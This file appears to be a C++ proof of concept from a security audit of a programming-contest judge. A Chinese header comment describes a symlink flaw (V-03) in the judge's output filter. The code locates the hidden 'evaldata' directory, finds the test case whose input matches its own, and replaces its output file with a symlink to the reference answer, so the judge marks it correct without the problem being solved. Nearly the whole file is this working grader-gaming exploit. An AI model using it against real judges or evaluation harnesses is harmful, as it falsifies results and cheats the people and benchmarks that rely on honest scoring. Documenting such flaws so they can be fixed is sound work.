// 漏洞编号: V-03  (输出文件符号链接被 filter 跟随)
// 原理: sampletest 在选手程序退出后 unlink(out) 再调用 filter;
//       filter 用 fopen(out,"r") 打开, 不检查 O_NOFOLLOW / S_ISREG。
//       选手程序在退出前把 cwd 下的 <task>.out 做成指向标准答案的符号链接,
//       filter 就会直接读到答案文件内容, 判为正确。
// 依赖: 与 05 相同的 evaldata 自动定位逻辑。
#include <cstdio>
#include <cstring>
#include <string>
#include <vector>
#include <dirent.h>
#include <unistd.h>
#include <sys/stat.h>

static std::string readfile(const std::string &p) {
    FILE *f = std::fopen(p.c_str(), "rb");
    if (!f) return std::string();
    std::string s; char buf[4096]; size_t n;
    while ((n = std::fread(buf, 1, sizeof(buf), f)) > 0) s.append(buf, n);
    std::fclose(f);
    return s;
}
static std::string find_evaldata() {
    char cwd[4096]; if (!getcwd(cwd, sizeof(cwd))) return "";
    std::string d(cwd);
    for (int i = 0; i < 8; ++i) {
        std::string c = d + "/evaldata"; struct stat st;
        if (stat(c.c_str(), &st) == 0 && S_ISDIR(st.st_mode)) return c;
        size_t p = d.rfind('/'); if (p == std::string::npos || p == 0) break;
        d = d.substr(0, p);
    }
    return "";
}

int main() {
    std::string task; char b[4096];
    if (!getcwd(b, sizeof(b))) return 1;
    DIR *dp = opendir(b);
    if (dp) { struct dirent *e; while ((e = readdir(dp))) {
        std::string n = e->d_name;
        if (n.size() > 3 && n.substr(n.size()-3) == ".in") { task = n.substr(0, n.size()-3); break; }
    } closedir(dp); }
    if (task.empty()) return 1;

    std::string myin = readfile(task + ".in");
    std::string ed = find_evaldata();
    if (ed.empty()) { std::fprintf(stderr, "[poc] evaldata not found\n"); return 1; }

    DIR *d2 = opendir(ed.c_str());
    if (!d2) return 1;
    struct dirent *e2;
    while ((e2 = readdir(d2))) {
        std::string n = e2->d_name;
        if (n.size() < 4 || n.substr(n.size()-3) != ".in") continue;
        if (n.compare(0, task.size(), task) != 0) continue;
        if (readfile(ed + "/" + n) != myin) continue;
        std::string ans = ed + "/" + n.substr(0, n.size()-3) + ".ans";
        std::string out = task + ".out";
        unlink(out.c_str());                       // 覆盖评测器可能留下的空文件
        if (symlink(ans.c_str(), out.c_str()) == 0)
            std::fprintf(stderr, "[poc] symlink %s -> %s\n", out.c_str(), ans.c_str());
        else
            perror("symlink");
        break;
    }
    closedir(d2);
    return 0;
}
